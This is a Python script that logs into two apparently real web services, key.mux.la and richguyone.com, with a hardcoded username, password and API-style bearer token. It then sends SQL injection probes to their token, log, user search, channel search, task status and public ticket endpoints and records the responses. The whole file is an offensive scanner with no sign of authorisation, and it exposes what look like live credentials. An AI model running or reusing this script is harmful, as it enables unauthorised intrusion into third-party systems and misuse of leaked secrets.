#!/usr/bin/env python3
import json, time, urllib.request, urllib.error, urllib.parse, datetime
OUT = "se245688_out.txt"; L = []
def log(*a):
    s = " ".join(str(x) for x in a); L.append(s); print(s, flush=True)
    try: open(OUT, "w").write("\n".join(L) + "\n")
    except Exception: pass
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
def call(method, url, body=None, headers=None, timeout=20):
    data = json.dumps(body).encode() if body is not None else None
    h = {"User-Agent": UA, "Accept": "application/json, text/plain, */*"}
    if headers: h.update(headers)
    if data: h["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), time.time() - t0
    except Exception as ex:
        return -1, repr(ex), time.time() - t0
def row(tag, st, body, dt):
    b = body.replace("\n", " ")[:420]
    log(f"[{tag}] -> {st} ({dt:.2f}s) len={len(body)} {b!r}")
def main():
    log("SE245688 START", datetime.datetime.utcnow().isoformat())
    B = "https://key.mux.la"
    st, body, dt = call("POST", B + "/api/user/login", {"username": "mike_wilson", "password": "Rk9mT4xWq2Zp7b"})
    row("km_login", st, body, dt)
    tok = None; uid = None
    try:
        j = json.loads(body); d = j.get("data") or {}
        tok = d.get("access_token") or d.get("accessToken")
        uid = d.get("id") or (d.get("user") or {}).get("id") or 284
        log("km_login_parsed has_tok=", bool(tok), "uid=", uid)
    except Exception as ex:
        log("km_login_parse_err", repr(ex))
    H = {"Authorization": "Bearer " + (tok or ""), "New-Api-User": str(uid or 284)}
    st, body, dt = call("GET", B + "/api/user/self", headers=H)
    row("km_self", st, body, dt)
    H2 = {"Authorization": "Bearer sk-WLg58tmhUtvVTHy7YGljDgkz91RgAdFJdezhWk9Eawvl36bC", "New-Api-User": "284"}
    st, body, dt = call("GET", B + "/api/user/self", headers=H2)
    row("km_self_relaytok", st, body, dt)
    probes = [
        ("km_token_base", "/api/token/?p=0&size=10", H),
        ("km_token_p_q", "/api/token/?p=0%27&size=10", H),
        ("km_token_size_q", "/api/token/?p=0&size=10%27", H),
        ("km_token_keyword_q", "/api/token/?p=0&size=10&keyword=" + urllib.parse.quote("a'"), H),
        ("km_logself_base", "/api/log/self?p=0&page_size=10", H),
        ("km_logself_p_q", "/api/log/self?p=0%27&page_size=10", H),
        ("km_logself_ps_q", "/api/log/self?p=0&page_size=10%27", H),
        ("km_logself_type_q", "/api/log/self?p=0&page_size=10&type=0%27", H),
        ("km_logself_model_q", "/api/log/self?p=0&page_size=10&model_name=" + urllib.parse.quote("grok'"), H),
        ("km_logself_token_q", "/api/log/self?p=0&page_size=10&token_name=" + urllib.parse.quote("t'"), H),
        ("km_logself_ts_q", "/api/log/self?p=0&page_size=10&start_timestamp=" + urllib.parse.quote("0'"), H),
        ("km_logself_ts_bool", "/api/log/self?p=0&page_size=10&start_timestamp=0%20OR%201=1", H),
        ("km_log_base", "/api/log/?p=0&page_size=10", H),
        ("km_user_search_q", "/api/user/search?keyword=" + urllib.parse.quote("a'"), H),
        ("km_channel_search_q", "/api/channel/search?keyword=" + urllib.parse.quote("a'"), H),
        ("km_pricing", "/api/pricing", H),
    ]
    for tag, p, hh in probes:
        st, body, dt = call("GET", B + p, headers=hh); row(tag, st, body, dt); time.sleep(0.5)
    R = "https://richguyone.com"; RH = {"Origin": R, "Referer": R + "/"}
    tests = [
        ("rg_kv_1", "GET", "/api/kvtgemeni/google/status?taskId=1", None),
        ("rg_kv_999999", "GET", "/api/kvtgemeni/google/status?taskId=999999", None),
        ("rg_kv_0", "GET", "/api/kvtgemeni/google/status?taskId=0", None),
        ("rg_kv_q", "GET", "/api/kvtgemeni/google/status?taskId=" + urllib.parse.quote("1'"), None),
        ("rg_kv_or_true", "GET", "/api/kvtgemeni/google/status?taskId=" + urllib.parse.quote("1' OR '1'='1"), None),
        ("rg_kv_or_false", "GET", "/api/kvtgemeni/google/status?taskId=" + urllib.parse.quote("999999' OR '1'='2"), None),
        ("rg_ticket_base", "POST", "/api/tickets/public", {"action": "lookup", "ticketNo": "1", "accessKey": "1"}),
        ("rg_ticket_or", "POST", "/api/tickets/public", {"action": "lookup", "ticketNo": "' OR 1=1 -- ", "accessKey": "1"}),
        ("rg_ticket_or2", "POST", "/api/tickets/public", {"action": "lookup", "ticketNo": "1' OR '1'='1' -- ", "accessKey": "x"}),
        ("rg_ticket_q", "POST", "/api/tickets/public", {"action": "lookup", "ticketNo": "'", "accessKey": "'"}),
    ]
    for tag, m, p, b in tests:
        st, body, dt = call(m, R + p, b, headers=RH); row(tag, st, body, dt); time.sleep(0.6)
    log("SE245688 DONE", datetime.datetime.utcnow().isoformat())
if __name__ == "__main__":
    try: main()
    except Exception as ex: log("FATAL", repr(ex))
